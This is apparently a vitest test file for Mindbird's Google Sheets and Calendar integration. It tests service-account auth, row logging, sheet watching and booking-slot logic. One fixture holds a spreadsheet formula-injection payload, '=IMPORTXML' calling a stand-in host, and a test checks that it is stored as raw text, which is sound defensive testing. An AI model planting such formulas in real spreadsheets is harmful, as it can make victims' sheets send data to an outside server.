// Google Sheets and Google Calendar, connected by sharing with Mindbird's
// service account.
//
// Every request is checked against what Google's API reference says it takes
// (paths, the RAW input option, the freeBusy body), so a drift fails here
// rather than in a business's sheet. Phone numbers and names are synthetic.
import { describe, it, expect, vi, beforeEach, afterEach } from "vitest";
import { generateKeyPairSync, createVerify } from "node:crypto";

const h = vi.hoisted(() => ({
  tenant: "t1" as string | null,
  connections: [] as { row: Record<string, unknown>; secrets: Record<string, string> }[],
  ingested: [] as Record<string, unknown>[],
  ingestOutcome: { outcome: "processed", detail: "1 message scheduled." } as { outcome: string; detail: string },
  activity: [] as unknown[],
}));
vi.mock("../ai-tenant", () => ({ aiTenantId: () => h.tenant, isolationOn: () => false }));
vi.mock("../integrations/store", () => ({
  connectedWithSecrets: async (tenantId: string, kinds: string[]) => h.connections.filter(c => c.row.tenantId === tenantId && kinds.includes(c.row.kind as string)),
  noteActivity: async (_i: unknown, p: unknown) => { h.activity.push(p); },
}));
vi.mock("../integrations/ingest", () => ({
  ingestEvents: async (_i: unknown, events: Record<string, unknown>[]) => {
    h.ingested.push(...events);
    return events.map(e => ({ eventKey: e.eventKey, ...h.ingestOutcome }));
  },
}));

const { privateKey, publicKey } = generateKeyPairSync("rsa", {
  modulusLength: 2048,
  privateKeyEncoding: { type: "pkcs8", format: "pem" },
  publicKeyEncoding: { type: "spki", format: "pem" },
});
const ROBOT = "mindbird-bot@mindbird-prod.iam.gserviceaccount.com";
const KEY_JSON = JSON.stringify({ type: "service_account", client_email: ROBOT, private_key: privateKey });

const auth = await import("../integrations/google/auth");
const sheets = await import("../integrations/google/sheets");
const watch = await import("../integrations/google/sheetwatch");
const cal = await import("../integrations/google/calendar");

// A scripted fetch: each call recorded, answered by the first matching rule.
type Rule = { match: RegExp; method?: string; status?: number | (() => number); json?: unknown | ((body: unknown) => unknown) };
let calls: { url: string; method: string; body: unknown; headers: Record<string, string> }[] = [];
function serve(rules: Rule[]) {
  vi.stubGlobal("fetch", async (url: string, init: RequestInit = {}) => {
    const method = init.method ?? "GET";
    let body: unknown = null;
    if (typeof init.body === "string") { try { body = JSON.parse(init.body); } catch { body = init.body; } }
    calls.push({ url, method, body, headers: (init.headers ?? {}) as Record<string, string> });
    if (/oauth2\.googleapis\.com\/token/.test(url)) return Response.json({ access_token: "tok-1", expires_in: 3600 });
    const r = rules.find(x => x.match.test(decodeURIComponent(url)) && (!x.method || x.method === method));
    if (!r) throw new TypeError(`fetch failed: ${method} ${url}`);
    const status = typeof r.status === "function" ? r.status() : r.status ?? 200;
    const json = typeof r.json === "function" ? (r.json as (b: unknown) => unknown)(body) : r.json;
    return new Response(json === undefined || status === 204 ? null : JSON.stringify(json), { status });
  });
}
const google = () => calls.filter(c => !/oauth2/.test(c.url));

beforeEach(() => {
  calls = []; h.connections = []; h.ingested = []; h.activity = []; h.tenant = "t1";
  h.ingestOutcome = { outcome: "processed", detail: "1 message scheduled." };
  process.env.GOOGLE_SERVICE_ACCOUNT_JSON = KEY_JSON;
  auth.resetGoogleToken();
});
afterEach(() => { vi.unstubAllGlobals(); delete process.env.GOOGLE_SERVICE_ACCOUNT_JSON; });

// ── Mindbird's Google account ────────────────────────────────────────────────

describe("the service account", () => {
  it("reads the key pasted as JSON, as base64, or with escaped newlines", () => {
    expect(auth.serviceAccount()?.email).toBe(ROBOT);
    process.env.GOOGLE_SERVICE_ACCOUNT_JSON = Buffer.from(KEY_JSON).toString("base64");
    expect(auth.serviceAccount()?.email).toBe(ROBOT);
    // A dashboard that keeps the key's "\n" as two characters.
    process.env.GOOGLE_SERVICE_ACCOUNT_JSON = KEY_JSON.replace(/\\n/g, "\\\\n");
    expect(JSON.parse(process.env.GOOGLE_SERVICE_ACCOUNT_JSON).private_key).toContain("\\n");
    expect(auth.serviceAccount()?.privateKey).toBe(privateKey);
  });

  it("is absent, not guessed, when the key is missing or is not a service account", () => {
    delete process.env.GOOGLE_SERVICE_ACCOUNT_JSON;
    expect(auth.googleRobotEmail()).toBeNull();
    process.env.GOOGLE_SERVICE_ACCOUNT_JSON = JSON.stringify({ client_email: "someone@gmail.com", private_key: privateKey });
    expect(auth.serviceAccount()).toBeNull();
    process.env.GOOGLE_SERVICE_ACCOUNT_JSON = "{not json";
    expect(auth.serviceAccount()).toBeNull();
  });

  it("signs an RS256 assertion Google can verify, for exactly the two scopes", () => {
    const jwt = auth.signedAssertion(auth.serviceAccount()!, 1_800_000_000);
    const [hd, cl, sig] = jwt.split(".");
    expect(createVerify("RSA-SHA256").update(`${hd}.${cl}`).verify(publicKey, Buffer.from(sig, "base64url"))).toBe(true);
    const claims = JSON.parse(Buffer.from(cl, "base64url").toString());
    expect(claims).toMatchObject({ iss: ROBOT, aud: "https://oauth2.googleapis.com/token", iat: 1_800_000_000, exp: 1_800_003_600 });
    expect(claims.scope.split(" ").sort()).toEqual(["https://www.googleapis.com/auth/calendar", "https://www.googleapis.com/auth/spreadsheets"]);
  });

  it("asks Google for a token once, then reuses it", async () => {
    serve([]);
    expect(await auth.googleAccessToken()).toBe("tok-1");
    expect(await auth.googleAccessToken()).toBe("tok-1");
    const tokenCalls = calls.filter(c => /oauth2/.test(c.url));
    expect(tokenCalls).toHaveLength(1);
    expect(String(tokenCalls[0].body)).toContain("grant_type=urn%3Aietf%3Aparams%3Aoauth%3Agrant-type%3Ajwt-bearer");
  });

  it("explains a key Google no longer accepts, without echoing it", async () => {
    vi.stubGlobal("fetch", async () => Response.json({ error: "invalid_grant" }, { status: 400 }));
    const err = (await auth.googleAccessToken().then(() => new Error("no error"), (e: unknown) => e)) as Error;
    expect(err.message).toMatch(/no longer accepts Mindbird's service account key/);
    expect(err.message).not.toContain("PRIVATE KEY");
  });
});

// ── Sheets ───────────────────────────────────────────────────────────────────

const SHEET_ID = "1AbCdEfGhIjKlMnOpQrStUvWxYz0123456789";
const SHEET_URL = `https://docs.google.com/spreadsheets/d/${SHEET_ID}/edit#gid=0`;

describe("sheet links and ranges", () => {
  it("finds the id in a pasted link or takes a bare id", () => {
    expect(sheets.spreadsheetIdFrom(SHEET_URL)).toBe(SHEET_ID);
    expect(sheets.spreadsheetIdFrom(SHEET_ID)).toBe(SHEET_ID);
    expect(sheets.spreadsheetIdFrom("https://example.com/not-a-sheet")).toBeNull();
    expect(sheets.spreadsheetIdFrom("")).toBeNull();
  });

  it("quotes tab names, doubling a quote inside", () => {
    expect(sheets.a1("Fee reminders", "A1")).toBe("'Fee reminders'!A1");
    expect(sheets.a1("Asha's list", "C2")).toBe("'Asha''s list'!C2");
  });

  it("letters columns past Z", () => {
    expect([0, 25, 26, 51, 52].map(sheets.colLetter)).toEqual(["A", "Z", "AA", "AZ", "BA"]);
  });

  it("knows the Phone, Name, Email and status columns from the header row", () => {
    const c = sheets.columnsOf(["Student Name", "WhatsApp No", "Email ID", "Fee Amount", "Mindbird status"]);
    expect(c).toMatchObject({ name: 0, phone: 1, email: 2, status: 4 });
    expect(sheets.columnKeys(["Student Name", "Fee Amount", "", "Fee Amount", "Mindbird status"])).toEqual(["student_name", "fee_amount", "", "fee_amount_d", ""]);
  });
});

describe("logging events to a sheet", () => {
  const lead = { key: "lead.created" as const, channelId: null, platform: "whatsapp" as const, phone: "919876500001", name: "Asha Verma", text: "=IMPORTXML(\"http://evil.test\")" };

  it("appends one row, RAW, so a lead's text is never run as a formula", async () => {
    serve([{ match: /values\/'Mindbird leads'!A1:append/, method: "POST", json: {} }]);
    const out = await sheets.googleSheetsProvider.send({ event: lead, config: { spreadsheetId: SHEET_ID, events: "lead.created" }, secrets: { token: "x" }, portalUrl: null });
    expect(out.sent).toBe(true);
    const c = google()[0];
    expect(c.url).toContain("valueInputOption=RAW");
    expect(c.headers.Authorization).toBe("Bearer tok-1");
    const row = (c.body as { values: string[][] }).values[0];
    expect(row.slice(1)).toEqual(["New lead", "Asha Verma", "+919876500001", "WhatsApp", "", "=IMPORTXML(\"http://evil.test\")"]);
  });

  it("puts a deleted tab back and still logs the row", async () => {
    let appends = 0;
    serve([
      { match: /:append/, method: "POST", status: () => (appends++ === 0 ? 400 : 200), json: () => (appends === 1 ? { error: { message: "Unable to parse range: 'Mindbird leads'!A1" } } : {}) },
      { match: /:batchUpdate$/, method: "POST", json: {} },
    ]);
    const out = await sheets.googleSheetsProvider.send({ event: lead, config: { spreadsheetId: SHEET_ID }, secrets: { token: "x" }, portalUrl: null });
    expect(out.detail).toMatch(/was missing/);
    expect(JSON.stringify(google().find(c => /:batchUpdate$/.test(c.url))!.body)).toContain("addSheet");
    const second = google().filter(c => /:append/.test(c.url))[1].body as { values: string[][] };
    expect(second.values[0]).toEqual(sheets.LEAD_HEADERS);
  });

  it("tells the business to share again when access is gone", async () => {
    serve([{ match: /:append/, method: "POST", status: 403, json: { error: { message: "denied" } } }]);
    await expect(sheets.googleSheetsProvider.send({ event: lead, config: { spreadsheetId: SHEET_ID }, secrets: { token: "x" }, portalUrl: null }))
      .rejects.toThrow(`add ${ROBOT} as an Editor`);
  });
});

describe("connecting a sheet", () => {
  const meta = { properties: { title: "Fee reminders 2026" }, sheets: [{ properties: { title: "Send" } }, { properties: { title: "Old" } }] };

  it("says exactly what to share, with Mindbird's address, when Google refuses", async () => {
    serve([{ match: /spreadsheets\/1Ab/, status: 403, json: { error: { message: "The caller does not have permission" } } }]);
    const r = await sheets.googleSheetsProvider.connect({ config: { spreadsheetUrl: SHEET_URL, sendTab: "Send", events: "none" }, secrets: { token: "x" } });
    expect(r.ok).toBe(false);
    expect(r.detail).toContain(`add ${ROBOT} as an Editor`);
  });

  it("refuses a link that isn't a sheet, and a sheet with nothing to do", async () => {
    serve([]);
    expect((await sheets.googleSheetsProvider.connect({ config: { spreadsheetUrl: "hello" }, secrets: { token: "x" } })).detail).toMatch(/Paste the sheet's link/);
    expect((await sheets.googleSheetsProvider.connect({ config: { spreadsheetUrl: SHEET_URL, events: "none" }, secrets: { token: "x" } })).detail).toMatch(/Choose what this sheet is for/);
    expect(google()).toHaveLength(0);
  });

  it("names the tabs that do exist when the one typed doesn't", async () => {
    serve([{ match: /fields=/, json: meta }]);
    const r = await sheets.googleSheetsProvider.connect({ config: { spreadsheetUrl: SHEET_URL, sendTab: "Sent", events: "none" }, secrets: { token: "x" } });
    expect(r.detail).toBe("This sheet has no tab called “Sent”. Its tabs are: “Send”, “Old”.");
  });

  it("needs a Phone column", async () => {
    serve([{ match: /fields=/, json: meta }, { match: /values\/'Send'!A1:AZ/, json: { values: [["Name", "Amount"]] } }]);
    const r = await sheets.googleSheetsProvider.connect({ config: { spreadsheetUrl: SHEET_URL, sendTab: "Send", events: "none" }, secrets: { token: "x" } });
    expect(r.detail).toMatch(/needs a column called Phone/);
  });

  it("marks every row already there, adds the status column, and remembers it did", async () => {
    serve([
      { match: /fields=/, json: meta },
      { match: /values\/'Send'!A1:AZ/, json: { values: [["Name", "Phone", "Fee Amount"], ["Asha", "9876500001", "12000"], [], ["Ravi", "9876500002", "8000"]] } },
      { match: /values:batchUpdate/, method: "POST", json: {} },
    ]);
    const r = await sheets.googleSheetsProvider.connect({ config: { spreadsheetUrl: SHEET_URL, sendTab: "Send", events: "none" }, secrets: { token: "x" } });
    expect(r.ok).toBe(true);
    expect(r.detail).toMatch(/The 2 rows already there were marked and won't be messaged/);
    expect(r.config).toMatchObject({ spreadsheetId: SHEET_ID, sheetTitle: "Fee reminders 2026", sendColumns: "name,phone,fee_amount", baselineFor: `${SHEET_ID}|Send` });
    const write = google().find(c => /values:batchUpdate/.test(c.url))!.body as { valueInputOption: string; data: { range: string; values: string[][] }[] };
    expect(write.valueInputOption).toBe("RAW");
    expect(write.data.map(d => d.range)).toEqual(["'Send'!D1", "'Send'!D2", "'Send'!D4"]);
    expect(write.data[0].values).toEqual([["Mindbird status"]]);
  });

  it("does not mark rows again when the same tab is saved again", async () => {
    serve([
      { match: /fields=/, json: meta },
      { match: /values\/'Send'!A1:AZ/, json: { values: [["Name", "Phone", "Mindbird status"], ["Asha", "9876500001", ""]] } },
      { match: /values:batchUpdate/, method: "POST", json: {} },
    ]);
    const r = await sheets.googleSheetsProvider.connect({ config: { spreadsheetUrl: SHEET_URL, sendTab: "Send", events: "none", baselineFor: `${SHEET_ID}|Send` }, secrets: { token: "x" } });
    expect(r.ok).toBe(true);
    expect(google().some(c => /values:batchUpdate/.test(c.url))).toBe(false);
  });

  it("creates the log tab with its headings when events are ticked", async () => {
    serve([
      { match: /fields=/, json: meta },
      { match: /:batchUpdate$/, method: "POST", json: {} },
      { match: /values\/'Mindbird leads'!A1:AZ/, json: {} },
      { match: /values:batchUpdate/, method: "POST", json: {} },
    ]);
    const r = await sheets.googleSheetsProvider.connect({ config: { spreadsheetUrl: SHEET_URL, events: "lead.created" }, secrets: { token: "x" } });
    expect(r.ok).toBe(true);
    expect(JSON.stringify(google().find(c => /:batchUpdate$/.test(c.url))!.body)).toContain("\"title\":\"Mindbird leads\"");
    expect(JSON.stringify(google().find(c => /values:batchUpdate/.test(c.url))!.body)).toContain("\"When\",\"Event\",\"Name\",\"Phone\"");
  });

  it("can't connect anything when Mindbird has no Google account set up", async () => {
    delete process.env.GOOGLE_SERVICE_ACCOUNT_JSON;
    serve([]);
    const r = await sheets.googleSheetsProvider.connect({ config: { spreadsheetUrl: SHEET_URL, sendTab: "Send" }, secrets: { token: "x" } });
    expect(r).toMatchObject({ ok: false });
    expect(r.detail).toMatch(/GOOGLE_SERVICE_ACCOUNT_JSON/);
  });
});

// ── Rows → messages ──────────────────────────────────────────────────────────

const conn = (tenantId: string, config: Record<string, string> = {}) => ({
  row: { id: `c-${tenantId}`, tenantId, kind: "google_sheets", status: "connected", config: { spreadsheetId: SHEET_ID, sheetTitle: "Fees", sendTab: "Send", ...config } },
  secrets: { token: "x" },
});

describe("watching a tab", () => {
  const rows = [
    ["Name", "Phone", "Fee Amount", "Mindbird status"],
    ["Asha", "98765 00001", "12,000", "Done 2 Nov 2026, 10:00 am: 1 message scheduled."],
    ["Ravi", "98765 00002", "8,000"],
    ["Meena", "not a number", "5,000", ""],
    [],
  ];

  it("sends only rows without a status, and writes each outcome back in one call", async () => {
    h.connections = [conn("t1")];
    serve([
      { match: /values\/'Send'!A1:AZ/, json: { values: rows } },
      { match: /values:batchUpdate/, method: "POST", json: {} },
    ]);
    const r = await watch.drainSheetRows();
    expect(google()).toHaveLength(2);   // one read, one write: the quota is shared by every business
    expect(r).toMatchObject({ tabs: 1, rows: 2 });
    expect(h.ingested.map(e => e.phone)).toEqual(["919876500002", ""]);
    const ravi = h.ingested[0] as { eventKey: string; data: Record<string, unknown>; attributes: Record<string, string>; name: string; externalId: string };
    expect(ravi.eventKey).toBe("google_sheets.row_added");
    expect(ravi.name).toBe("Ravi");
    expect(ravi.data).toMatchObject({ name: "Ravi", fee_amount: "8,000", row: 3, tab: "Send" });
    expect(ravi.attributes).toEqual({ sheet_name: "Ravi", sheet_fee_amount: "8,000" });   // prefixed; the phone is not an attribute
    expect(ravi.externalId).toMatch(/^row:[0-9a-f]{40}$/);
    const write = google()[1].body as { data: { range: string; values: string[][] }[] };
    expect(write.data.map(d => d.range)).toEqual(["'Send'!D3", "'Send'!D4"]);
    expect(write.data[0].values[0][0]).toMatch(/^Done .*1 message scheduled\.$/);
  });

  it("says why a row was skipped, in the row", () => {
    expect(watch.statusText("ignored", "")).toMatch(/^Skipped .*no valid WhatsApp number/);
    expect(watch.statusText("failed", "Template not approved.")).toMatch(/^Failed .*Template not approved\. Clear this cell to try again\.$/);
  });

  it("marks a row that was already sent, rather than leaving it looking queued", async () => {
    h.connections = [conn("t1")];
    h.ingestOutcome = { outcome: "duplicate", detail: "Already received" };
    serve([
      { match: /values\/'Send'!A1:AZ/, json: { values: [rows[0], rows[2]] } },
      { match: /values:batchUpdate/, method: "POST", json: {} },
    ]);
    await watch.drainSheetRows();
    const write = google()[1].body as { data: { values: string[][] }[] };
    expect(write.data[0].values[0][0]).toMatch(/^Already handled/);
  });

  it("the row id changes with the row's content, not with its status", () => {
    const a = watch.rowExternalId(SHEET_ID, "Send", 3, ["Ravi", "98765", ""], 2);
    expect(watch.rowExternalId(SHEET_ID, "Send", 3, ["Ravi", "98765", "Failed …"], 2)).toBe(a);
    expect(watch.rowExternalId(SHEET_ID, "Send", 3, ["Ravi", "98766", ""], 2)).not.toBe(a);
    expect(watch.rowExternalId(SHEET_ID, "Send", 4, ["Ravi", "98765", ""], 2)).not.toBe(a);
  });

  it("reads only the sheets of the business this pass is for", async () => {
    h.connections = [conn("t1"), conn("t2", { spreadsheetId: "2ZzZzZzZzZzZzZzZzZzZzZzZzZz" })];
    serve([{ match: /values\/'Send'!A1:AZ/, json: { values: [rows[0]] } }, { match: /values:batchUpdate/, method: "POST", json: {} }]);
    await watch.drainSheetRows();
    expect(google().every(c => c.url.includes(SHEET_ID))).toBe(true);
  });

  it("reads nobody's sheet when no business is in context", async () => {
    h.tenant = null;
    h.connections = [conn("t1")];
    serve([]);
    expect(await watch.drainSheetRows()).toEqual({ tabs: 0, rows: 0, failed: 0 });
    expect(google()).toHaveLength(0);
  });

  it("shows a lost share on the connection instead of failing the whole job", async () => {
    h.connections = [conn("t1")];
    serve([{ match: /values\//, status: 403, json: { error: { message: "denied" } } }]);
    const r = await watch.drainSheetRows();
    expect(r.failed).toBe(1);
    expect(JSON.stringify(h.activity)).toContain(`add ${ROBOT} as an Editor`);
  });

  it("skips connections with no tab to watch", async () => {
    h.connections = [conn("t1", { sendTab: "" })];
    serve([]);
    expect((await watch.drainSheetRows()).tabs).toBe(0);
  });
});

// ── Calendar ─────────────────────────────────────────────────────────────────

describe("booking settings", () => {
  it("reads times and days the way people write them", () => {
    expect(["10:00", "10", "10am", "7 pm", "19:30", "12am", "12pm"].map(cal.parseClock)).toEqual([600, 600, 600, 1140, 1170, 0, 720]);
    expect(cal.parseClock("25:00")).toBeNull();
    expect(cal.parseClock("noon")).toBeNull();
    expect(cal.parseDays("Mon-Sat")).toEqual([1, 2, 3, 4, 5, 6]);
    expect(cal.parseDays("Mon, Wed, Fri")).toEqual([1, 3, 5]);
    expect(cal.parseDays("Fri-Mon")).toEqual([0, 1, 5, 6]);
    expect(cal.parseDays("Funday")).toBeNull();
  });

  it("defaults the rest and lists every problem at once", () => {
    expect(cal.bookingSettings({ calendarId: "a@b.com" }).settings).toMatchObject({ slotMinutes: 30, startMin: 600, endMin: 1140, days: [1, 2, 3, 4, 5, 6], noticeMinutes: 120, daysAhead: 7 });
    const bad = cal.bookingSettings({ calendarId: "", slotMinutes: "5", workStart: "19:00", workEnd: "10:00", daysAhead: "90" });
    expect(bad.settings).toBeNull();
    expect(bad.problems).toHaveLength(4);
  });
});

describe("free times (India time, though the server runs on UTC)", () => {
  const s = cal.bookingSettings({ calendarId: "a@b.com" }).settings!;
  // Tue 3 Nov 2026, 09:00 IST.
  const now = new Date("2026-11-03T03:30:00Z");
  const ist = (d: Date) => cal.slotLabels(d).full;

  it("starts after the notice period, inside working hours", () => {
    const slots = cal.freeSlots(s, [], now);
    expect(ist(slots[0])).toBe("Tue 3 Nov, 11:00 am");
    const tuesday = slots.filter(x => cal.slotLabels(x).dayKey === "2026-11-03");
    expect(ist(tuesday[tuesday.length - 1])).toBe("Tue 3 Nov, 6:30 pm");   // the last 30 minutes end at 7
  });

  it("leaves out busy times, but not the moment a meeting ends", () => {
    const busy = [{ start: new Date("2026-11-03T05:30:00Z"), end: new Date("2026-11-03T06:30:00Z") }];   // 11:00–12:00 IST
    const tuesday = cal.freeSlots(s, busy, now).map(x => cal.slotLabels(x).time).slice(0, 2);
    expect(tuesday).toEqual(["12:00 pm", "12:30 pm"]);
  });

  it("skips days off", () => {
    const days = new Set(cal.freeSlots(s, [], now).map(x => cal.slotLabels(x).day.slice(0, 3)));
    expect(days.has("Sun")).toBe(false);
    expect(days.has("Sat")).toBe(true);
  });
});

describe("connecting a calendar", () => {
  const CAL = "team@example.com";
  const config = { calendarId: CAL };

  it("says how to share it when Google can't see it", async () => {
    serve([{ match: /calendars\/team@example\.com$/, status: 404, json: { error: { message: "Not Found" } } }]);
    const r = await cal.connectCalendar(config);
    expect(r.ok).toBe(false);
    expect(r.detail).toContain(`add ${ROBOT}, and choose "Make changes to events"`);
  });

  it("catches a calendar shared read-only before any customer meets it", async () => {
    serve([
      { match: /calendars\/team@example\.com$/, json: { summary: "Team", timeZone: "Asia/Kolkata" } },
      { match: /\/events\?sendUpdates=none$/, method: "POST", status: 403, json: { error: { message: "Forbidden" } } },
    ]);
    const r = await cal.connectCalendar(config);
    expect(r.detail).toBe(`Mindbird can see “Team” but can't add bookings to it. In its sharing settings, change ${ROBOT} to "Make changes to events".`);
  });

  it("proves it can add, cleans up after itself, and names the next free time", async () => {
    serve([
      { match: /calendars\/team@example\.com$/, json: { summary: "Team", timeZone: "Asia/Kolkata" } },
      { match: /\/events\?sendUpdates=none$/, method: "POST", json: { id: "probe1" } },
      { match: /\/events\/probe1/, method: "DELETE", status: 204 },
      { match: /freeBusy$/, method: "POST", json: { calendars: { [CAL]: { busy: [] } } } },
    ]);
    const r = await cal.connectCalendar(config);
    expect(r.ok).toBe(true);
    expect(r.detail).toMatch(/^Connected to “Team”\. The next free time is /);
    const probe = google().find(c => c.method === "POST" && /\/events/.test(c.url))!;
    expect((probe.body as { start: { dateTime: string }; attendees?: unknown }).start.dateTime).toBe("2000-01-01T00:00:00Z");
    expect((probe.body as { attendees?: unknown }).attendees).toBeUndefined();   // nobody is notified
    expect(google().some(c => c.method === "DELETE" && /probe1/.test(c.url))).toBe(true);
    expect(r.config).toEqual({ calendarName: "Team" });
  });

  it("refuses bad settings without calling Google", async () => {
    serve([]);
    const r = await cal.connectCalendar({ calendarId: CAL, workDays: "someday" });
    expect(r.detail).toMatch(/working days/);
    expect(google()).toHaveLength(0);
  });

  it("treats a per-calendar freeBusy error as no access", async () => {
    serve([{ match: /freeBusy$/, method: "POST", json: { calendars: { [CAL]: { errors: [{ reason: "notFound" }] } } } }]);
    await expect(cal.busyBetween(CAL, new Date(), new Date(Date.now() + 3600_000))).rejects.toMatchObject({ status: 404 });
  });
});
